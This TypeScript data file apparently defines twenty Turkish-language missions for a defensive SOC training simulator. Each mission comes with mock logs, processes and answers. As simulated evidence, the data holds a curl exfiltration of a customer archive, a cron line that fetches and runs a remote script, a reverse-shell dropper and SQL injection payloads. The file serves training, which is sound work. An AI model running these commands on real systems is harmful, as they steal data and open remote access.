import type { SocMission } from '../types/simulator';

export const SOC_MISSIONS: SocMission[] = [
  {
    missionId: 'M01',
    order: 1,
    missionClass: 'TerminalBasicsMission',
    missionName: 'SOC Terminaline Giriş',
    description:
      'Vardiya devir notunu okuyarak aktif operasyon doğrulama kodunu ekrana yazdır.',
    objective:
      'Mevcut dizini listele (ls) ve devir notu dosyasını okuyarak doğrulama kodunu görüntüle.',
    hint: 'ls ile dosyaları listele, ardından cat welcome.txt komutunu çalıştır.',
    difficulty: 1,
    rewardXp: 100,
    rewardScore: 100,
    rewardItem: 'SOC Erişim Kartı',
    scenarioData: {
      startPath: ['home', 'analist'],
      fileTree: {
        '/': {
          home: {
            analist: {
              'welcome.txt':
                '=== CYBER SIMULATOR SOC MERKEZİ ===\nHoş geldin analist. Aktif vardiya başladı.\nOperasyon Doğrulama Kodu: SOC-2026\nSistem durumu normal. Sonraki görev için hazır ol.',
              'notes.txt':
                'Temel komutlar: ls, pwd, cd, cat, grep, scan, decode, block, help',
            },
          },
          var: {
            log: {
              'boot.log': '[OK] SOC terminal oturumu başlatıldı.\n[OK] Ağ izleme aktif.',
            },
          },
        },
      },
      solution: {},
    },
  },
  {
    missionId: 'M02',
    order: 2,
    missionClass: 'HiddenConfigMission',
    missionName: 'Gizli Yapılandırma Dosyası',
    description:
      'Sunucuda nokta (.) ile başlayan gizli bir yapılandırma dosyası içinde erişim anahtarı saklı.',
    objective:
      'Gizli dosyaları listele (-a) ve anahtar değerini (KEY_...) terminalde görüntüle.',
    hint: 'ls -a ile gizli dosyayı gör, ardından cat .secret_config yaz.',
    difficulty: 1,
    rewardXp: 150,
    rewardScore: 120,
    rewardItem: 'Gizli Dosya Tarayıcısı',
    scenarioData: {
      startPath: ['etc', 'soc'],
      fileTree: {
        '/': {
          etc: {
            soc: {
              'app.conf': 'service=soc-gateway\nport=8443\nmode=production',
              '.secret_config':
                '# Hassas Yapılandırma\nAPI_ENV=PROD\nACCESS_KEY=KEY_ALPHA_99\nROTATE=2026-12-31',
            },
          },
        },
      },
      solution: {},
    },
  },
  {
    missionId: 'M03',
    order: 3,
    missionClass: 'AuthLogAnalysisMission',
    missionName: 'Kimlik Doğrulama Log Analizi',
    description:
      'SSH sunucusuna yapılan başarısız giriş denemeleri auth.log dosyasında birikti.',
    objective:
      'grep komutuyla auth.log dosyasını süzerek saldırganın IP adresini tespit et.',
    hint: 'grep FAILED auth.log veya grep invalid auth.log komutunu çalıştır.',
    difficulty: 1,
    rewardXp: 200,
    rewardScore: 140,
    rewardItem: 'Log Süzme Modülü',
    scenarioData: {
      startPath: ['var', 'log'],
      fileTree: {
        '/': {
          var: {
            log: {
              'auth.log': [
                '2026-04-12 08:11:02 sshd[1201]: Accepted publickey for admin from 10.0.1.14 port 52411',
                '2026-04-12 08:12:44 sshd[1208]: FAILED password for root from 185.220.101.45 port 44102',
                '2026-04-12 08:12:47 sshd[1209]: FAILED password for root from 185.220.101.45 port 44108',
                '2026-04-12 08:12:51 sshd[1210]: FAILED password for admin from 185.220.101.45 port 44119',
                '2026-04-12 08:13:20 sshd[1215]: Accepted password for deploy from 10.0.2.21 port 49812',
              ].join('\n'),
              'syslog': 'kernel: eth0 link up 1000Mbps\ncron: backup job finished',
            },
          },
        },
      },
      solution: {},
    },
  },
  {
    missionId: 'M04',
    order: 4,
    missionClass: 'PortDiscoveryMission',
    missionName: 'Açık Port Keşfi',
    description:
      'İç ağdaki 10.10.1.5 hedef sunucusunda şifrelenmemiş tehlikeli bir yönetim servisi açık olabilir.',
    objective: 'scan komutuyla hedef IP adresini tarayıp açık Telnet portunu ortaya çıkar.',
    hint: 'scan 10.10.1.5 komutunu çalıştır.',
    difficulty: 2,
    rewardXp: 200,
    rewardScore: 150,
    rewardItem: 'Nmap Keşif Kiti',
    scenarioData: {
      startPath: ['home', 'analist'],
      fileTree: {
        '/': {
          home: {
            analist: {
              'targets.txt': 'Dahili Tarama Kapsamı:\n10.10.1.5 - Eski Uygulama Sunucusu\n10.10.1.12 - DB Node',
            },
          },
        },
      },
      networkMap: {
        '10.10.1.5':
          'PORT     STATE  SERVICE\n22/tcp   open   ssh (OpenSSH 8.9)\n23/tcp   open   telnet (RİSKLİ - Şifresiz!)\n80/tcp   open   http (nginx 1.24)',
        '10.10.1.12':
          'PORT     STATE  SERVICE\n5432/tcp open   postgresql (İç ağ kısıtlı)',
      },
      solution: {},
    },
  },
  {
    missionId: 'M05',
    order: 5,
    missionClass: 'ServiceAuditMission',
    missionName: 'Zafiyetli Servis Denetimi',
    description:
      'Uygulama sunucusunun servis denetim raporunda kritik bir arka kapı zafiyeti işaretlendi.',
    objective:
      'services klasöründeki raporu veya ağ taramasını inceleyerek CVE arka kapı kodunu bul.',
    hint: 'cd services && cat audit.log veya find audit yazarak dosyayı bul ve cat ile oku.',
    difficulty: 2,
    rewardXp: 250,
    rewardScore: 160,
    rewardItem: 'CVE Denetim Defteri',
    scenarioData: {
      startPath: ['opt'],
      fileTree: {
        '/': {
          opt: {
            services: {
              'inventory.txt': 'vsftpd 2.3.4\nnginx 1.24.0\nopenssh 9.1p1',
              'audit.log':
                '[HIGH] 10.10.2.8:21 vsftpd 2.3.4 — BACKDOOR_CVE_2011 tespit edildi!\n[LOW] nginx server header gizlenmeli.',
            },
          },
        },
      },
      networkMap: {
        '10.10.2.8':
          'PORT    STATE  SERVICE\n21/tcp  open   vsftpd 2.3.4 (BACKDOOR_CVE_2011)\n443/tcp open   https',
      },
      solution: {},
    },
  },
  {
    missionId: 'M06',
    order: 6,
    missionClass: 'PayloadDecodeMission',
    missionName: 'Base64 Yük Çözümleme',
    description:
      'İzlenen şüpheli HTTP isteğinden Base64 ile kodlanmış bir komut yükü ele geçirildi.',
    objective:
      'decode komutuyla payload.b64 dosyasındaki gizli veriyi çöz ve C2 yönlendirme dizgesini çıkar.',
    hint: 'cat payload.b64 | decode komutunu kullanabilirsin.',
    difficulty: 2,
    rewardXp: 250,
    rewardScore: 170,
    rewardItem: 'Yük Çözümleyici',
    scenarioData: {
      startPath: ['tmp', 'capture'],
      fileTree: {
        '/': {
          tmp: {
            capture: {
              'payload.b64': 'QzJfSU5ESVJfMTAuMC4wLjk=',
              'capture_note.txt': 'Kaynak: şüpheli beacon başlığı. Format: Base64',
            },
          },
        },
      },
      solution: {},
    },
  },
  {
    missionId: 'M07',
    order: 7,
    missionClass: 'BruteForceBlockMission',
    missionName: 'Brute-Force Saldırısını Engelleme',
    description:
      'Dış bir IP adresi saniyede onlarca kez yönetici hesabına parola denemesi yapıyor.',
    objective:
      'ssh_alerts.log dosyasını inceleyip saldırgan IP adresini block komutuyla güvenlik duvarında engelle.',
    hint: 'cat ssh_alerts.log ile saldırgan IP adresini bul, sonra block 45.33.22.11 çalıştır.',
    difficulty: 2,
    rewardXp: 300,
    rewardScore: 180,
    rewardItem: 'Firewall Kural Seti',
    scenarioData: {
      startPath: ['var', 'log'],
      fileTree: {
        '/': {
          var: {
            log: {
              'ssh_alerts.log': [
                '[ALERT] 09:01:12 45.33.22.11 -> 10.0.0.5 (142 failed SSH attempts)',
                '[ALERT] 09:01:19 45.33.22.11 -> 10.0.0.5 (219 failed SSH attempts)',
                '[INFO]  09:01:25 10.0.0.14 -> 10.0.0.5 (authorized monitoring check)',
              ].join('\n'),
            },
          },
        },
      },
      whois: {
        '45.33.22.11': 'AS63949 — Anonim VPN Çıkış Düğümü (Brute-Force Kaynağı)',
      },
      solution: {
        blocked: ['45.33.22.11'],
      },
    },
  },
  {
    missionId: 'M08',
    order: 8,
    missionClass: 'MalwareIoCMission',
    missionName: 'Zararlı Yazılım IoC Avı',
    description:
      'EDR sistemi kritik bir sunucuda bilinen bir Linux truva atı imzası bildirdi.',
    objective:
      'find veya grep kullanarak EDR loglarında zararlı yazılımın tam imzasını tespit et.',
    hint: 'find edr veya cat /var/log/edr.log yazarak tehdit imzasını görüntüle.',
    difficulty: 3,
    rewardXp: 300,
    rewardScore: 190,
    rewardItem: 'IoC İstihbarat Akışı',
    scenarioData: {
      startPath: ['home', 'analist'],
      fileTree: {
        '/': {
          home: {
            analist: {
              'brief.txt': 'EDR kayıtları /var/log altında saklanıyor. Kritik imza adını raporla.',
            },
          },
          var: {
            log: {
              'edr.log': [
                '[INFO] 11:02:11 sensor=web-01 status=healthy',
                '[WARN] 11:04:33 sensor=app-02 unsigned binary /tmp/.kworker',
                '[CRIT] 11:04:40 sensor=app-02 SIGNATURE MATCH: Trojan.Linux.Agent.X',
              ].join('\n'),
            },
          },
        },
      },
      solution: {},
    },
  },
  {
    missionId: 'M09',
    order: 9,
    missionClass: 'LateralMovementMission',
    missionName: 'Yanal Hareketi Durdurma',
    description:
      'Ele geçirilmiş bir iç ağ istemcisinden SMB üzerinden diğer sunuculara yayılma girişimi görülüyor.',
    objective:
      'netstat veya lateral.log ile yanal hareket yapan kaynağı tespit edip block komutuyla izole et.',
    hint: 'netstat komutunu çalıştır, ardından block 172.16.9.9 ile iç kaynağı engelle.',
    difficulty: 3,
    rewardXp: 350,
    rewardScore: 200,
    rewardItem: 'Ağ İzolasyon Anahtarı',
    scenarioData: {
      startPath: ['var', 'log'],
      fileTree: {
        '/': {
          var: {
            log: {
              'lateral.log': [
                '12:14:02 SMB SCAN 172.16.9.9 -> 172.16.1.10:445 (DENIED)',
                '12:14:04 SMB SCAN 172.16.9.9 -> 172.16.1.11:445 (DENIED)',
                '12:14:05 SMB EXEC 172.16.9.9 -> 172.16.1.15:445 (SUCCESS - psexec)',
              ].join('\n'),
            },
          },
        },
      },
      connections: [
        'TCP ESTABLISHED 172.16.1.15:445  <- 172.16.9.9:51822   smb-relay',
        'TCP LISTEN      0.0.0.0:22       <- 0.0.0.0:0          sshd',
      ],
      solution: {
        blocked: ['172.16.9.9'],
      },
    },
  },
  {
    missionId: 'M10',
    order: 10,
    missionClass: 'C2TakedownMission',
    missionName: 'C2 Sunucusunu Kesme',
    description:
      'Çalışan zararlı ajan dış bir Komuta-Kontrol (C2) sunucusuna düzenli sinyal gönderiyor.',
    objective:
      'netstat ve whois ile C2 sunucu IP adresini doğrula ve block komutuyla bağlantıyı kes.',
    hint: 'netstat ile dış bağlantıyı bul, whois 91.198.174.192 ile doğrula ve block 91.198.174.192 çalıştır.',
    difficulty: 3,
    rewardXp: 400,
    rewardScore: 220,
    rewardItem: 'Temel SOC Sertifikası',
    scenarioData: {
      startPath: ['home', 'analist'],
      fileTree: {
        '/': {
          home: {
            analist: {
              'beacon_alert.txt':
                'Her 30 saniyede bir şüpheli şifreli HTTPS beacon çıkışı saptandı. netstat çıktısını incele.',
            },
          },
        },
      },
      connections: [
        'TCP ESTABLISHED 10.0.4.12:49210  -> 91.198.174.192:443  beacon_svc',
        'TCP ESTABLISHED 10.0.4.12:51200  -> 10.0.0.2:53         dns-client',
      ],
      whois: {
        '91.198.174.192': 'AS200130 — Bilinen Zararlı C2 Altyapısı (Yüksek Risk)',
      },
      solution: {
        blocked: ['91.198.174.192'],
      },
    },
  },
  {
    missionId: 'M11',
    order: 11,
    missionClass: 'TopAttackerMission',
    missionName: 'Log Havuzunda Saldırgan Avı',
    description:
      'Web güvenlik duvarı erişim günlüğünde yüzlerce istek arasından en yoğun saldıran tekil IP adresini bul.',
    objective:
      'Boru hattı (cut, sort, uniq -c, sort -nr) kullanarak en çok istek gönderen saldırgan IP’yi bul ve engelle.',
    hint: 'cut -d" " -f1 access.log | sort | uniq -c | sort -nr | head -1 çalıştırıp çıkan IP’yi block et.',
    difficulty: 3,
    rewardXp: 450,
    rewardScore: 240,
    rewardItem: 'SIEM Boru Hattı Aracı',
    scenarioData: {
      startPath: ['var', 'log', 'nginx'],
      fileTree: {
        '/': {
          var: {
            log: {
              nginx: {
                'access.log': [
                  '10.0.0.14 GET /health 200',
                  '203.0.113.77 POST /login 401',
                  '192.0.2.19 GET /index.html 200',
                  '203.0.113.77 POST /login 401',
                  '203.0.113.77 POST /admin 403',
                  '198.51.100.8 GET /robots.txt 200',
                  '203.0.113.77 POST /login 401',
                  '203.0.113.77 POST /wp-login.php 404',
                  '10.0.0.14 GET /health 200',
                  '203.0.113.77 POST /login 401',
                  '192.0.2.19 GET /about 200',
                  '203.0.113.77 POST /api/token 401',
                ].join('\n'),
              },
            },
          },
        },
      },
      whois: {
        '203.0.113.77': 'AS64512 — Dağıtık Botnet Düğümü',
      },
      solution: {
        blocked: ['203.0.113.77'],
      },
    },
  },
  {
    missionId: 'M12',
    order: 12,
    missionClass: 'ExfiltrationMission',
    missionName: 'Veri Sızdırmayı Durdurma',
    description:
      'İç ağdan dış bir IP adresine aktif olarak büyük hacimli arşiv dosyası gönderiliyor.',
    objective:
      'ps ve netstat ile veri sızdıran süreci sonlandır (kill) ve hedef IP adresini engelle (block).',
    hint: 'kill 4412 ve block 198.51.100.42 komutlarını çalıştır.',
    difficulty: 4,
    rewardXp: 500,
    rewardScore: 260,
    rewardItem: 'DLP Müdahale Kalkanı',
    scenarioData: {
      startPath: ['home', 'analist'],
      fileTree: {
        '/': {
          home: {
            analist: {
              'dlp_alert.txt':
                'UYARI: /backup/customers.tar.gz dışa aktarılıyor! Hem süreci öldür hem hedef IP’yi engelle.',
            },
          },
        },
      },
      processes: {
        '102': { user: 'root', cmd: '/usr/sbin/sshd -D' },
        '2840': { user: 'postgres', cmd: '/usr/lib/postgresql/15/bin/postgres' },
        '4412': {
          user: 'www-data',
          cmd: 'curl -T /backup/customers.tar.gz http://198.51.100.42:9000/upload',
        },
      },
      connections: [
        'TCP ESTABLISHED 10.0.5.22:55120 -> 198.51.100.42:9000  curl (PID 4412)',
      ],
      solution: {
        killed: ['4412'],
        blocked: ['198.51.100.42'],
      },
    },
  },
  {
    missionId: 'M13',
    order: 13,
    missionClass: 'LayeredEncodingMission',
    missionName: 'Katmanlı Şifre Çözme',
    description:
      'Saldırgan C2 adresini Hex → Base64 → ROT13 olmak üzere üç katmanlı gizleme ile saklamış.',
    objective:
      'Boru hattıyla secret.hex dosyasını çözerek gerçek C2 IP adresini bul ve engelle.',
    hint: 'cat secret.hex | hex | decode | rot13 komutunu çalıştır, çıkan IP’yi block et.',
    difficulty: 4,
    rewardXp: 550,
    rewardScore: 280,
    rewardItem: 'Kripto Analiz Modülü',
    scenarioData: {
      startPath: ['tmp', 'malware'],
      fileTree: {
        '/': {
          tmp: {
            malware: {
              'secret.hex': '554449394d5467314c6a45354f5334784d4467754e54553d',
              'analyst_note.txt': 'İpucu sırası: hex -> Base64 decode -> rot13',
            },
          },
        },
      },
      solution: {
        blocked: ['185.199.108.55'],
      },
    },
  },
  {
    missionId: 'M14',
    order: 14,
    missionClass: 'FileIntegrityMission',
    missionName: 'Dosya Bütünlüğü Doğrulama',
    description:
      'İkili dosyaların SHA-256 özetleri manifest.sha256 ile karşılaştırıldığında bir dosya değiştirilmiş olabilir.',
    objective:
      'sha256 ile /usr/local/bin altındaki dosyaları manifest ile karşılaştır ve bozulmuş dosyayı karantinaya al.',
    hint: 'sha256 /usr/local/bin/sshd_helper ile manifest.sha256 dosyasını karşılaştır, sonra quarantine /usr/local/bin/sshd_helper yaz.',
    difficulty: 4,
    rewardXp: 600,
    rewardScore: 300,
    rewardItem: 'FIM Bütünlük Denetçisi',
    scenarioData: {
      startPath: ['usr', 'local', 'bin'],
      fileTree: {
        '/': {
          usr: {
            local: {
              bin: {
                'manifest.sha256': [
                  'e29dc93259e0640abf8b64443049ffc11b9be69e74efe9f94e3da07cb3984ba6  /usr/local/bin/sshd_helper',
                  '087ef0e3036fcb1d113caa857fa86744a2858a01c300e2a9d8d27adb30248f68  /usr/local/bin/healthd',
                ].join('\n'),
                sshd_helper: 'ELF64::sshd_helper::BACKDOOR_PATCHED_0xDEAD',
                healthd: 'ELF64::healthd::v4.1::verified-signature',
              },
            },
          },
        },
      },
      solution: {
        quarantined: ['/usr/local/bin/sshd_helper'],
      },
    },
  },
  {
    missionId: 'M15',
    order: 15,
    missionClass: 'TimelineForensicsMission',
    missionName: 'Adli Zaman Çizelgesi Analizi',
    description:
      'Farklı kaynaklardan toplanan olay kayıtlarında ilk sızma anını kesin olarak belirle.',
    objective:
      'timeline.log dosyasını inceleyip saldırganın ilk başarılı erişim saatini (SS:DD:SN) submit ile raporla.',
    hint: 'grep SUCCESS timeline.log veya cat timeline.log çalıştır, ardından submit 14:22:09 yaz.',
    difficulty: 4,
    rewardXp: 650,
    rewardScore: 320,
    rewardItem: 'Zaman Çizelgesi Kronometresi',
    scenarioData: {
      startPath: ['var', 'forensics'],
      fileTree: {
        '/': {
          var: {
            forensics: {
              'timeline.log': [
                '14:19:41 [IDS]  PORT_SCAN from 89.248.167.131',
                '14:20:55 [AUTH] FAILED ssh login root from 89.248.167.131',
                '14:22:09 [AUTH] SUCCESS ssh login backup from 89.248.167.131 (İLK İHLAL)',
                '14:23:18 [SYS]  crontab modified by backup',
                '14:25:04 [NET]  reverse shell initiated to 89.248.167.131:4444',
              ].join('\n'),
            },
          },
        },
      },
      solution: {
        answer: '14:22:09',
      },
    },
  },
  {
    missionId: 'M16',
    order: 16,
    missionClass: 'RansomwareResponseMission',
    missionName: 'Fidye Yazılımı Müdahalesi',
    description:
      'Dosya sunucusunda şifreleme işlemi aktif olarak çalışıyor ve anahtar sunucusuna bağlanıyor.',
    objective:
      'ps ile şifreleme sürecini durdur (kill) ve netstat ile görünen anahtar sunucu IP adresini engelle (block).',
    hint: 'ps ve netstat inceledikten sonra kill 7781 ve block 194.26.135.88 komutlarını çalıştır.',
    difficulty: 4,
    rewardXp: 650,
    rewardScore: 340,
    rewardItem: 'Fidye Kurtarma Kiti',
    scenarioData: {
      startPath: ['srv', 'files'],
      fileTree: {
        '/': {
          srv: {
            files: {
              'README_LOCK.txt': 'Dosyalarınız şifrelenmeye başlandı! Acil müdahale gerekiyor.',
            },
          },
        },
      },
      processes: {
        '410': { user: 'root', cmd: '/sbin/systemd --system' },
        '7781': { user: 'svc-file', cmd: '/tmp/cryptor_x64 --encrypt /srv/files --key-host 194.26.135.88' },
      },
      connections: [
        'TCP ESTABLISHED 10.0.8.40:59011 -> 194.26.135.88:443  cryptor_x64 (PID 7781)',
      ],
      solution: {
        killed: ['7781'],
        blocked: ['194.26.135.88'],
      },
    },
  },
  {
    missionId: 'M17',
    order: 17,
    missionClass: 'SqlInjectionTraceMission',
    missionName: 'SQL Enjeksiyonu İz Sürme',
    description:
      'Web uygulama loglarında UNION SELECT tabanlı bir SQL enjeksiyonu saldırısı tespit edildi.',
    objective:
      'Saldırganın IP adresini engelle (block) ve hedef aldığı veritabanı tablo adını submit ile raporla.',
    hint: 'grep UNION sqli.log çalıştır; block 104.244.72.15 ve submit users komutlarını gir.',
    difficulty: 5,
    rewardXp: 700,
    rewardScore: 360,
    rewardItem: 'WAF İmza Paketi',
    scenarioData: {
      startPath: ['var', 'log', 'web'],
      fileTree: {
        '/': {
          var: {
            log: {
              web: {
                'sqli.log': [
                  '10.0.1.8 GET /products?id=12 HTTP/1.1 200',
                  "104.244.72.15 GET /products?id=12' UNION SELECT username,password FROM users-- 200",
                  "104.244.72.15 GET /products?id=12' OR '1'='1-- 200",
                ].join('\n'),
              },
            },
          },
        },
      },
      solution: {
        blocked: ['104.244.72.15'],
        answer: 'users',
      },
    },
  },
  {
    missionId: 'M18',
    order: 18,
    missionClass: 'PersistenceHuntMission',
    missionName: 'Kalıcılık Mekanizması Avı',
    description:
      'Saldırgan yeniden başlatma sonrası geri dönmek için zamanlanmış görev (cron) bırakmış.',
    objective:
      'Zararlı cron dosyasını karantinaya al (quarantine) ve içindeki Base64 C2 IP adresini çözüp engelle (block).',
    hint: 'cat /etc/cron.d/sys_update | grep curl incele, NzcuMjQ3LjE4MS4xNjI= değerini decode et, sonra quarantine /etc/cron.d/sys_update ve block 77.247.181.162 çalıştır.',
    difficulty: 5,
    rewardXp: 750,
    rewardScore: 380,
    rewardItem: 'Kalıcılık Avcı Aracı',
    scenarioData: {
      startPath: ['etc', 'cron.d'],
      fileTree: {
        '/': {
          etc: {
            'cron.d': {
              'logrotate': '0 0 * * * root /usr/sbin/logrotate /etc/logrotate.conf',
              'sys_update':
                '*/5 * * * * root curl -s http://$(echo NzcuMjQ3LjE4MS4xNjI= | base64 -d)/beacon.sh | sh',
            },
          },
        },
      },
      solution: {
        quarantined: ['/etc/cron.d/sys_update'],
        blocked: ['77.247.181.162'],
      },
    },
  },
  {
    missionId: 'M19',
    order: 19,
    missionClass: 'PivotChainMission',
    missionName: 'Pivot Zincirini Kırma',
    description:
      'Saldırgan DMZ üzerindeki ara sunucudan (10.20.30.40) geçerek dış C2 düğümüne (195.123.220.14) tünel kurmuş.',
    objective:
      'pivot.log ve netstat çıktılarını inceleyerek hem iç pivot hem dış C2 IP adresini engelle.',
    hint: 'block 10.20.30.40 ve block 195.123.220.14 komutlarını çalıştır.',
    difficulty: 5,
    rewardXp: 800,
    rewardScore: 400,
    rewardItem: 'Tünel Tespit Radarı',
    scenarioData: {
      startPath: ['var', 'log'],
      fileTree: {
        '/': {
          var: {
            log: {
              'pivot.log': [
                '[TUNNEL] 195.123.220.14 -> 10.20.30.40:2222 (SSH SOCKS Proxy)',
                '[TUNNEL] 10.20.30.40 -> 10.0.10.5:3389 (Internal RDP Pivot)',
              ].join('\n'),
            },
          },
        },
      },
      connections: [
        'TCP ESTABLISHED 10.20.30.40:2222 <- 195.123.220.14:61004  ssh-tunnel',
        'TCP ESTABLISHED 10.0.10.5:3389   <- 10.20.30.40:48011     rdp-pivot',
      ],
      solution: {
        blocked: ['10.20.30.40', '195.123.220.14'],
      },
    },
  },
  {
    missionId: 'M20',
    order: 20,
    missionClass: 'KillChainMission',
    missionName: 'Tam Kill-Chain Operasyonu',
    description:
      'Gelişmiş bir tehdit aktörü aynı anda dropper dosyası, aktif reverse-shell süreci ve şifrelenmiş C2 bağlantısı kullanıyor.',
    objective:
      'C2 IP’yi decode edip engelle (block), aktif shell sürecini öldür (kill) ve dropper.sh dosyasını karantinaya al (quarantine).',
    hint: 'cat /opt/agent/c2.b64 | decode ile IP’yi çöz -> block 185.220.102.250, kill 9024, quarantine /opt/agent/dropper.sh.',
    difficulty: 5,
    rewardXp: 900,
    rewardScore: 500,
    rewardItem: 'SOC Direktörü Nişanı',
    scenarioData: {
      startPath: ['opt', 'agent'],
      fileTree: {
        '/': {
          opt: {
            agent: {
              'c2.b64': 'MTg1LjIyMC4xMDIuMjUw',
              'dropper.sh': '#!/bin/sh\nnohup /tmp/.rshell 185.220.102.250 4444 >/dev/null 2>&1 &',
              'incident_brief.txt':
                'SON OPERASYON:\n1) c2.b64 dosyasını çöz ve C2 IP adresini engelle.\n2) ps çıktısındaki zararlı reverse-shell sürecini sonlandır.\n3) /opt/agent/dropper.sh dosyasını karantinaya al.',
            },
          },
        },
      },
      processes: {
        '512': { user: 'root', cmd: '/usr/sbin/cron -f' },
        '9024': { user: 'root', cmd: '/tmp/.rshell 185.220.102.250 4444' },
      },
      connections: [
        'TCP ESTABLISHED 10.0.9.9:53411 -> 185.220.102.250:4444  .rshell (PID 9024)',
      ],
      whois: {
        '185.220.102.250': 'AS205100 — APT Komuta-Kontrol Çıkış Düğümü (Kritik)',
      },
      solution: {
        blocked: ['185.220.102.250'],
        killed: ['9024'],
        quarantined: ['/opt/agent/dropper.sh'],
      },
    },
  },
];

export function getMissionById(missionId: string): SocMission | undefined {
  return SOC_MISSIONS.find((m) => m.missionId === missionId);
}
